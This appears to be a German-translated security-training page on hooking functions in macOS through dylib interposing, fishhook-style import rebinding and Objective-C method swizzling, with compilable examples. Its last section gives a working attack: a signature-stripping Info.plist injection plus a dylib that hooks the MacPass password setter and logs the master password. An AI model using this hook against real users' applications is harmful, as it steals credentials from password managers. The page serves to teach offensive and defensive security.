# <span class="translation-source-anchor" id="macos-function-hooking"></span>Funktions-Hooking unter macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Funktions-Interposing

Erstelle eine **dylib** mit einem Abschnitt **`__interpose` (`__DATA___interpose`)** (oder einem Abschnitt mit dem Flag **`S_INTERPOSING`**), der Tupel aus **Funktionszeigern** enthält, die auf die **Originalfunktionen** und die **Ersatzfunktionen** verweisen.

Füge die dylib dann mit **ein** (**`DYLD_INSERT_LIBRARIES`** ); das Interposing muss erfolgen, bevor die Haupt-App geladen wird. Offensichtlich gelten auch hier die [**Einschränkungen** für die Verwendung von **`DYLD_INSERT_LIBRARIES`** ](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>printf interponieren

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Die Umgebungsvariable **`DYLD_PRINT_INTERPOSING`** kann zum Debuggen des Interposings verwendet werden und gibt den Interposing-Vorgang aus.

Beachte außerdem, dass **Interposing zwischen dem Prozess und den geladenen Bibliotheken stattfindet**; mit dem Shared-Library-Cache funktioniert es nicht.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Dynamisches Interposing

Jetzt ist es auch möglich, eine Funktion dynamisch mit der Funktion **`dyld_dynamic_interpose`** zu interponieren. So lässt sich eine Funktion **programmgesteuert** zur **Laufzeit** interponieren, statt dies nur von **Anfang an** zu tun.

Es müssen lediglich die **Tupel** der **zu ersetzenden Funktion und der Ersatzfunktion** angegeben werden.

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Importtabellen-Rebinding (im Stil von fishhook)

Wenn du bereits Codeausführung **innerhalb des Prozesses** hast und eine **importierte C-Funktion** hooken möchtest, ohne das Ziel neu zu starten, ist **Symbol-Rebinding** eine sehr verbreitete Methode (bekannt gemacht durch **`fishhook`**).

Anstatt den Abschnitt **`__interpose`** zu verwenden, durchsucht diese Technik die Mach-O-Metadaten (`__LINKEDIT` -> Tabelle der indirekten Symbole -> `__la_symbol_ptr` / `__nl_symbol_ptr`) und **überschreibt den Import-Slot** , der vom aktuellen Image verwendet wird. Das ist sehr nützlich, um Funktionen in einem **bereits laufenden** Prozess oder mit **`rebind_symbols_image`** Funktionen in **nur einem Image** zu hooken.<sup>[[2]](#references)</sup>

> [!TIP]
> Dies betrifft nur Aufrufe, die tatsächlich über einen **Importzeiger** laufen. Wird die Zielfunktion **direkt im selben Image aufgerufen**, gibt es keinen importierten Slot zum Umschreiben; diese Technik erfasst diesen Aufruf daher nicht.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

In aktuellen macOS-Versionen liegen viele Ziele für das Rebinden nicht mehr auf beschreibbaren **`__DATA`** -Seiten. Rebinder müssen **`__DATA_CONST`** normalerweise vorübergehend beschreibbar machen, bevor sie den Zeiger patchen. Außerdem ist auf Apple Silicon / **`arm64e`** mit authentifizierten Zeigern und zusätzlicher Indirektion in **`__AUTH_CONST.__auth_got`** zu rechnen. Ein Rebinder, der nur die klassischen Abschnitte für verzögerte/nicht verzögerte Symbolzeiger durchsucht, kann daher einige Aufrufstellen übersehen.<sup>[[3]](#references)</sup>

> [!CAUTION]
> Die **`arm64e`** -ABI verwendet für viele Funktionszeiger **Pointer Authentication (PAC)** . Ungeprüfte Zeigerschreibvorgänge, die auf Intel früher funktionierten, können auf Apple Silicon eine Aufrufstelle beschädigen. Wenn du einen eigenen Rebinder oder Inline-Hooker schreibst, solltest du darauf vorbereitet sein, **`<ptrauth.h>`** -Hilfsfunktionen wie **`ptrauth_sign_unauthenticated`** oder **`ptrauth_auth_and_resign`** zu verwenden und gezielt auf **`arm64e`** -Zielen zu testen.

Weitere Details zu **`__AUTH`**, **`__AUTH_CONST`** und **`__auth_got`** finden Sie auf [dieser Seite](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## Method-Swizzling

In Objective-C wird eine Methode folgendermaßen aufgerufen: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Benötigt werden das **Objekt**, die **Methode** und die **Parameter**. Beim Aufruf einer Methode wird eine **Nachricht gesendet** , und zwar mithilfe der Funktion **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Das Objekt ist **`someObject`**, die Methode ist **`@selector(method1p1:p2:)`** und die Argumente sind **value1**, **value2**.

Anhand der Objektstrukturen lässt sich ein **Array von Methoden** erreichen, in dem die **Namen** und **Zeiger** auf den Methodencode **gespeichert** sind.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Beachten Sie, dass diese Informationen in der Binärdatei gespeichert sind, da auf Methoden und Klassen anhand ihrer Namen zugegriffen wird. Daher lassen sie sich mit `otool -ov </path/bin>` oder [`class-dump </path/bin>`](https://github.com/nygard/class-dump) auslesen.

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Auf die rohen Methoden zugreifen

Auf Informationen zu den Methoden wie Name, Anzahl der Parameter oder Adresse kann beispielsweise wie folgt zugegriffen werden:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Method Swizzling mit method_exchangeImplementations

Die Funktion **`method_exchangeImplementations`** ermöglicht es, die **Adresse** der **Implementierung** **Implementierung** der **einen Funktion mit der anderen**.

> [!CAUTION]
> Wenn also eine Funktion aufgerufen wird, wird **die andere ausgeführt**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> Wenn in diesem Fall der **Implementierungscode der legitimen** Methode den **Namen** der **Methode** **überprüft** , könnte er dieses Swizzling **erkennen** und verhindern, dass es ausgeführt wird.
>
> Die folgende Technik unterliegt dieser Einschränkung nicht.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Method Swizzling mit method_setImplementation

Die vorherige Variante ist ungewöhnlich, weil dabei die Implementierungen zweier Methoden gegeneinander ausgetauscht werden. Mit der Funktion **`method_setImplementation`** können Sie die **Implementierung** einer **Methode durch die einer anderen** **ändern** .

Denken Sie daran, die **Adresse der Implementierung der ursprünglichen Methode zu speichern** , wenn Sie sie aus der neuen Implementierung heraus aufrufen möchten. Tun Sie dies, bevor Sie sie überschreiben, da sich die Adresse später nur viel schwieriger ermitteln lässt.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Methodik von Hooking-Angriffen

Auf dieser Seite wurden verschiedene Möglichkeiten zum Hooken von Funktionen besprochen. Sie erforderten jedoch, **Code innerhalb des anzugreifenden Prozesses auszuführen**.

Am einfachsten lässt sich das erreichen, indem man eine [Dyld über Umgebungsvariablen oder durch Hijacking](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) injiziert. Allerdings denke ich, dass dies auch über eine [Dylib-Prozessinjektion](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port) möglich wäre.

Beide Optionen sind jedoch auf **ungeschützte** Binärdateien/Prozesse **beschränkt** . Sieh dir die einzelnen Techniken an, um mehr über ihre Einschränkungen zu erfahren.

Ein Angriff durch Function Hooking ist jedoch sehr spezifisch: Ein Angreifer führt ihn aus, um **vertrauliche Informationen aus einem Prozess zu stehlen** (andernfalls würde man einfach einen Prozessinjektionsangriff durchführen). Diese vertraulichen Informationen könnten sich in vom Benutzer heruntergeladenen Apps wie MacPass befinden.

Der Angriffsvektor wäre also, entweder eine Schwachstelle zu finden oder die Signatur der Anwendung zu entfernen und die Umgebungsvariable **`DYLD_INSERT_LIBRARIES`** über die Info.plist der Anwendung einzuschleusen, indem man etwa Folgendes hinzufügt:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

Anschließend muss die Anwendung **erneut registriert** werden:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Füge der Bibliothek den Hooking-Code hinzu, um die Informationen abzugreifen: Passwörter, Nachrichten …

> [!CAUTION]
> Beachte, dass macOS in neueren Versionen die Anwendung **nicht mehr ausführt** , wenn du die **Signatur entfernst** und die Binärdatei der Anwendung zuvor bereits ausgeführt wurde.

#### <span class="translation-source-anchor" id="library-example"></span>Bibliotheksbeispiel

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Method Swizzling – NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Eine Bibliothek, die das dynamische Neubinden von Symbolen in Mach-O-Binärdateien vereinfacht](https://github.com/facebook/fishhook)
- [3] [Zeigerauthentifizierung – Clang-Dokumentation](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


